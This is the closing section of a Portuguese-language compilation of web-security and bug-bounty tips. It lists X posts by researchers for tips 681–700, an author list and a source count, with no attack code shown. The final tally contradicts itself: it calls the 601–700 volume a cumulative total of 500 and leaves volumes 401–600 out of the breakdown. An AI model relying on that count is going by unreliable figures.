- **681.** [@insecrez — 18/04/2025 — post](https://x.com/insecrez/status/1913172929480712373) — 18/04/2025 07:09 (America/Fortaleza)
- **682.** [@insecrez — 22/04/2025 — post](https://x.com/insecrez/status/1914627745302093938) — 22/04/2025 07:30 (America/Fortaleza)
- **683.** [@whotfbunny — 19/07/2026 — post](https://x.com/whotfbunny/status/2078934192474452469) — 19/07/2026 17:05 (America/Fortaleza)
- **684.** [@albinowax — 25/10/2024 — post](https://x.com/albinowax/status/1849794101379502270) — 25/10/2024 09:44 (America/Fortaleza)
- **685.** [@albinowax — 04/02/2022 — post](https://x.com/albinowax/status/1489552149671563268) — 04/02/2022 07:51 (America/Fortaleza)
- **686.** [@insecrez — 20/04/2025 — post](https://x.com/insecrez/status/1913902966001516592) — 20/04/2025 07:30 (America/Fortaleza)
- **687.** [@x0_abdo — 28/08/2025 — post](https://x.com/x0_abdo/status/1961036042653270342) — 28/08/2025 09:00 (America/Fortaleza)
- **688.** [@spectat0rguy — 03/06/2025 — post](https://x.com/spectat0rguy/status/1929788520270287022) — 03/06/2025 03:33 (America/Fortaleza)
- **689.** [@damian_89_ — 21/07/2025 — post](https://x.com/damian_89_/status/1947255006266048617) — 21/07/2025 08:19 (America/Fortaleza)
- **690.** [@therceman — 04/07/2025 — post](https://x.com/therceman/status/1941241472147390878) — 04/07/2025 18:03 (America/Fortaleza)
- **691.** [@1024Cyber — 14/03/2026 — post](https://x.com/1024Cyber/status/2032707056554156121) — 14/03/2026 03:35 (America/Fortaleza)
- **692.** [@0xRAYAN7 — 12/01/2025 — post](https://x.com/0xRAYAN7/status/1878307812973162782) — 12/01/2025 02:07 (America/Fortaleza)
- **693.** [@0xRAYAN7 — 27/07/2025 — post](https://x.com/0xRAYAN7/status/1949406640698216454) — 27/07/2025 06:48 (America/Fortaleza)
- **694.** [@whotfbunny — 29/08/2026 — post](https://x.com/whotfbunny/status/2093788579722154179) — 29/08/2026 16:51 (America/Fortaleza)
- **695.** [@Yassineaboukir — 24/09/2016 — post](https://x.com/Yassineaboukir/status/779848475383042048) — 24/09/2016 22:02 (America/Fortaleza)
- **696.** [@BRuteLogic — 29/08/2023 — post](https://x.com/BRuteLogic/status/1696515745004524014) — 29/08/2023 10:30 (America/Fortaleza)
- **697.** [@zseano — 15/04/2021 — post](https://x.com/zseano/status/1382770646619422730) — 15/04/2021 15:59 (America/Fortaleza)
- **698.** [@zseano — 28/12/2020 — post](https://x.com/zseano/status/1343551053829206017) — 28/12/2020 10:35 (America/Fortaleza)
- **699.** [@albinowax — 12/01/2021 — post](https://x.com/albinowax/status/1348941899378417664) — 12/01/2021 07:36 (America/Fortaleza)
- **700.** [@zseano — 17/02/2020 — post](https://x.com/zseano/status/1229406689939554305) — 17/02/2020 11:06 (America/Fortaleza)

---

## Contagem das fontes deste volume

- Dicas: **100** (601–700)
- Posts únicos do X citados: **100**
- Autores únicos citados: **25**
- Fichas com reuso transparente de um post já citado neste volume: nenhuma
- Autores (ordem alfabética): @0xRAYAN7, @1024Cyber, @4osp3l, @albinowax, @BRuteLogic, @Bug_Breakdown, @CyberMehul, @damian_89_, @darkshadow2bd, @InonShkedy, @insecrez, @intigriti, @kassem_S94, @NinadMishra5, @NitinGavhane_, @Rhynorater, @rootxvishal, @spectat0rguy, @therceman, @viehgroup, @whotfbunny, @x0_abdo, @Yassineaboukir, @yogsec, @zseano

Fim do volume 601–700. Total acumulado validado: 500/1000 (100 originais + 100 no volume 101–200 + 100 no 201–300 + 100 no 301–400 + 100 neste). Faltam 500. Produzido em 9 de novembro de 2026 (America/Fortaleza) a partir de leituras públicas no X, sem publicar, curtir, seguir ou contatar nenhuma conta.
